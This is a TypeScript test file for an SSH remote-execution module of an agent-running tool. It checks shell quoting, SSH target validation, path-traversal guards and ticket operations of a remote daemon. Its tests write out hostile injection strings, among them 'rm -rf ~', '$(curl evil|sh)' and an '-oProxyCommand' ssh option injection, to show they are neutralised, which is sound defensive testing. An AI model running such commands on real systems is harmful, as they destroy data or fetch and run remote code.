import { test, expect, describe } from 'bun:test'
import { execFileSync } from 'node:child_process'
import {
  mkdtempSync,
  mkdirSync,
  writeFileSync,
  readFileSync,
  existsSync,
  realpathSync,
  rmSync,
} from 'node:fs'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { shq, isSafeSshTarget, remoteCommandForEngine, REMOTE_SCRIPT } from './remote'
import { repoStateKey } from './repo-state'

// ─── shq: the single shell-quoting primitive the whole remote path relies on ───
describe('shq shell-quoting', () => {
  test('passes safe tokens through unquoted', () => {
    expect(shq('abc-123')).toBe('abc-123')
    expect(shq('/usr/local/bin/codex')).toBe('/usr/local/bin/codex')
    expect(shq('user@host.example.com')).toBe('user@host.example.com')
  })

  test('single-quotes shell metacharacters', () => {
    expect(shq('; rm -rf ~')).toBe("'; rm -rf ~'")
    expect(shq('$(curl evil|sh)')).toBe("'$(curl evil|sh)'")
    expect(shq('`whoami`')).toBe("'`whoami`'")
    expect(shq('a b')).toBe("'a b'")
  })

  test('escapes embedded single quotes with the POSIX close-escape-reopen form', () => {
    expect(shq("a'b")).toBe("'a'\\''b'")
  })

  // The real proof: a correctly-quoted string is treated LITERALLY by a real
  // bash. If shq ever regressed to allow expansion, printf would emit something
  // other than the input and this fails.
  test('output is literal inside a real bash shell (no expansion / no injection)', () => {
    const payloads = [
      '$(echo INJECTED)',
      '`echo INJECTED`',
      'a; echo INJECTED',
      "x'y",
      'a b',
      '~/dir',
    ]
    for (const p of payloads) {
      const out = execFileSync('bash', ['-c', 'printf %s ' + shq(p)], { encoding: 'utf8' })
      expect(out).toBe(p)
    }
  })
})

// ─── isSafeSshTarget: blocks ssh argv option-injection (-oProxyCommand=…) ───
describe('isSafeSshTarget', () => {
  test('accepts real ssh destinations', () => {
    expect(isSafeSshTarget('user@host')).toBe(true)
    expect(isSafeSshTarget('myalias')).toBe(true)
    expect(isSafeSshTarget('10.0.0.2')).toBe(true)
  })

  test('rejects option-injection and malformed targets', () => {
    expect(isSafeSshTarget('-oProxyCommand=touch /tmp/pwned')).toBe(false)
    expect(isSafeSshTarget('-D1234')).toBe(false)
    expect(isSafeSshTarget('')).toBe(false)
    expect(isSafeSshTarget('   ')).toBe(false)
    expect(isSafeSshTarget('host\nrm -rf ~')).toBe(false)
    expect(isSafeSshTarget(undefined as unknown as string)).toBe(false)
  })
})

describe('remoteCommandForEngine', () => {
  test('wraps in a login shell and never leaves an injection-bearing cwd bare', () => {
    const cmd = remoteCommandForEngine(
      'codex',
      ['exec', '-s', 'danger-full-access'],
      '/tmp/x; rm -rf ~',
    )
    expect(cmd.startsWith('bash -lc ')).toBe(true)
    // A bare `cd -- /tmp/x; rm -rf ~` would be a disaster; the metacharacters
    // must be inside quotes. The unquoted `cd -- /tmp/x;` form must not appear.
    expect(cmd).not.toContain('cd -- /tmp/x;')
  })
})

// ─── REMOTE_SCRIPT executed locally via `node -e`, exactly as it runs on a
//     remote host over SSH. This is the only coverage of the stringified remote
//     daemon; it exercises the real code path, not a reimplementation. ───
function runRemoteScript(
  payload: Record<string, unknown>,
  opts: { cwd: string; home?: string; stateDir?: string },
): string {
  return execFileSync('node', ['-e', REMOTE_SCRIPT, JSON.stringify(payload)], {
    cwd: opts.cwd,
    env: {
      ...process.env,
      ...(opts.home ? { HOME: opts.home } : {}),
      ...(opts.stateDir ? { TERMINAL_REPO_STATE_DIR: opts.stateDir } : {}),
    },
    encoding: 'utf8',
  })
}

/** A temp sidecar root plus the backlog dir the remote script resolves for
 *  `repo` under it. Tickets are seeded there: past the migration sunset an
 *  in-repo `.TerMinal/backlog` is no longer read. */
function sidecarBacklog(repo: string): { stateDir: string; backlog: string } {
  const stateDir = realpathSync(mkdtempSync(join(tmpdir(), 'terminal-remote-state-')))
  return { stateDir, backlog: join(stateDir, repoStateKey(repo), 'backlog') }
}

function mkRepo(): string {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), 'terminal-remote-')))
  execFileSync('git', ['init', '-q'], { cwd: dir })
  return dir
}

describe('REMOTE_SCRIPT tickets.update', () => {
  test('applies acceptance criteria (previously silently dropped)', () => {
    const dir = mkRepo()
    const { stateDir, backlog } = sidecarBacklog(dir)
    try {
      mkdirSync(backlog, { recursive: true })
      const slug = '0001-test'
      writeFileSync(
        join(backlog, `${slug}.md`),
        [
          '---',
          'id: 1',
          'title: "Test"',
          'status: open',
          'priority: medium',
          'acceptance: []',
          '---',
          '',
          'body',
        ].join('\n'),
      )
      const acceptance = ['first criterion', 'second; rm -rf ~ criterion']
      const res = runRemoteScript(
        { op: 'tickets.update', slug, patch: { acceptance } },
        { cwd: dir, stateDir },
      )
      expect(res.trim()).toBe('true')

      // Round-trip through the remote reader proves the write is real & parseable.
      const got = JSON.parse(runRemoteScript({ op: 'tickets.get', slug }, { cwd: dir, stateDir }))
      expect(got.acceptance).toEqual(acceptance)

      const md = readFileSync(join(backlog, `${slug}.md`), 'utf8')
      expect(md).toContain('acceptance:\n')
      expect(md).toContain('- "first criterion"')
    } finally {
      rmSync(dir, { recursive: true, force: true })
      rmSync(stateDir, { recursive: true, force: true })
    }
  })
})

describe('REMOTE_SCRIPT files traversal guard', () => {
  test('refuses to delete a path outside the repo root', () => {
    const dir = mkRepo()
    const sentinel = join(dir, '..', `sentinel-${process.pid}`)
    try {
      writeFileSync(sentinel, 'keep me')
      const res = runRemoteScript(
        { op: 'files.delete', rel: `../sentinel-${process.pid}` },
        { cwd: dir },
      )
      expect(res.trim()).toBe('false')
      expect(existsSync(sentinel)).toBe(true)
    } finally {
      rmSync(dir, { recursive: true, force: true })
      rmSync(sentinel, { force: true })
    }
  })
})

describe('REMOTE_SCRIPT hitl.markRead', () => {
  test('persists readAt on the owning host so the fan-in stays read', () => {
    const dir = mkRepo()
    const home = realpathSync(mkdtempSync(join(tmpdir(), 'terminal-home-')))
    try {
      const cfgDir = join(home, '.config', 'TerMinal')
      mkdirSync(cfgDir, { recursive: true })
      writeFileSync(
        join(cfgDir, 'hitl.json'),
        JSON.stringify([
          { id: 'a', title: 'A', source: 'agent', status: 'open', createdAt: 1 },
          { id: 'b', title: 'B', source: 'agent', status: 'open', createdAt: 1, readAt: 42 },
          { id: 'c', title: 'C', source: 'agent', status: 'open', createdAt: 1 },
        ]),
      )

      const changed = runRemoteScript(
        { op: 'hitl.markRead', ids: ['a', 'b', 'missing'] },
        { cwd: dir, home },
      )
      expect(changed.trim()).toBe('1') // a flips; b was already read; missing is ignored

      // Round-trip through the same hitl.list the fan-in uses: a and b read, c not.
      const list = JSON.parse(runRemoteScript({ op: 'hitl.list' }, { cwd: dir, home }))
      const byId = Object.fromEntries(
        list.map((h: { id: string; readAt?: number }) => [h.id, h.readAt]),
      )
      expect(byId.a).toBeGreaterThan(0)
      expect(byId.b).toBe(42)
      expect(byId.c).toBeUndefined()
    } finally {
      rmSync(dir, { recursive: true, force: true })
      rmSync(home, { recursive: true, force: true })
    }
  })
})

describe('REMOTE_SCRIPT stale-run sweep', () => {
  test('finalizes a >2h running record but leaves a fresh one alone', () => {
    const dir = mkRepo()
    const home = realpathSync(mkdtempSync(join(tmpdir(), 'terminal-home-')))
    try {
      const runsDir = join(home, '.config', 'TerMinal', 'cron-runs')
      mkdirSync(runsDir, { recursive: true })
      const threeHoursAgo = Date.now() - 3 * 60 * 60 * 1000
      writeFileSync(
        join(runsDir, 'stale.json'),
        JSON.stringify({
          id: 'stale',
          source: 'agent',
          status: 'running',
          startedAt: threeHoursAgo,
        }),
      )
      writeFileSync(
        join(runsDir, 'fresh.json'),
        JSON.stringify({ id: 'fresh', source: 'agent', status: 'running', startedAt: Date.now() }),
      )

      const runs = JSON.parse(runRemoteScript({ op: 'runs.all' }, { cwd: dir, home }))
      const byId = Object.fromEntries(
        runs.map((r: { id: string; status: string }) => [r.id, r.status]),
      )
      expect(byId.stale).toBe('failed')
      expect(byId.fresh).toBe('running')

      // Persisted, not just corrected in the returned list.
      const onDisk = JSON.parse(readFileSync(join(runsDir, 'stale.json'), 'utf8'))
      expect(onDisk.status).toBe('failed')
      expect(onDisk.endedAt).toBeGreaterThan(0)
    } finally {
      rmSync(dir, { recursive: true, force: true })
      rmSync(home, { recursive: true, force: true })
    }
  })
})

describe('REMOTE_SCRIPT tickets.comment', () => {
  // Seeds in a temp sidecar and returns its root, which each call must pass.
  const seed = (dir: string, slug: string, body: string) => {
    const { stateDir, backlog } = sidecarBacklog(dir)
    mkdirSync(backlog, { recursive: true })
    writeFileSync(
      join(backlog, `${slug}.md`),
      [
        '---',
        'id: 1',
        'title: "Test"',
        'status: open',
        'priority: medium',
        'updated: 2020-01-01',
        '---',
        '',
        body,
      ].join('\n'),
    )
    return stateDir
  }

  test('appends a comment that the remote reader parses back out of the body', () => {
    const dir = mkRepo()
    const slug = '0001-test'
    const stateDir = seed(dir, slug, 'prose body')
    try {
      expect(
        runRemoteScript(
          {
            op: 'tickets.comment',
            slug,
            comment: { author: 'trevor', kind: 'human', body: 'first note' },
          },
          { cwd: dir, stateDir },
        ).trim(),
      ).toBe('true')

      const got = JSON.parse(runRemoteScript({ op: 'tickets.get', slug }, { cwd: dir, stateDir }))
      expect(got.comments.map((c: any) => c.body)).toEqual(['first note'])
      expect(got.comments[0].author).toBe('trevor')
      // The log must not bleed into the prose body agents are prompted with.
      expect(got.body.trim()).toBe('prose body')
      expect(got.updated).not.toBe('2020-01-01')
    } finally {
      rmSync(dir, { recursive: true, force: true })
      rmSync(stateDir, { recursive: true, force: true })
    }
  })

  test('a second comment appends rather than replacing, and agent authors round-trip', () => {
    const dir = mkRepo()
    const slug = '0001-test'
    const stateDir = seed(dir, slug, 'prose body')
    try {
      runRemoteScript(
        { op: 'tickets.comment', slug, comment: { author: 'trevor', kind: 'human', body: 'one' } },
        { cwd: dir, stateDir },
      )
      runRemoteScript(
        {
          op: 'tickets.comment',
          slug,
          comment: { author: 'docs', kind: 'agent', via: 'codex/gpt-5', body: 'two' },
        },
        { cwd: dir, stateDir },
      )
      const got = JSON.parse(runRemoteScript({ op: 'tickets.get', slug }, { cwd: dir, stateDir }))
      expect(got.comments.map((c: any) => c.body)).toEqual(['one', 'two'])
      expect(got.comments[1]).toMatchObject({ author: 'docs', kind: 'agent', via: 'codex/gpt-5' })
    } finally {
      rmSync(dir, { recursive: true, force: true })
      rmSync(stateDir, { recursive: true, force: true })
    }
  })

  test('a missing ticket returns false instead of throwing', () => {
    const dir = mkRepo()
    try {
      mkdirSync(join(dir, '.TerMinal', 'backlog'), { recursive: true })
      expect(
        runRemoteScript(
          {
            op: 'tickets.comment',
            slug: '9999-nope',
            comment: { author: 'trevor', kind: 'human', body: 'x' },
          },
          { cwd: dir },
        ).trim(),
      ).toBe('false')
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})
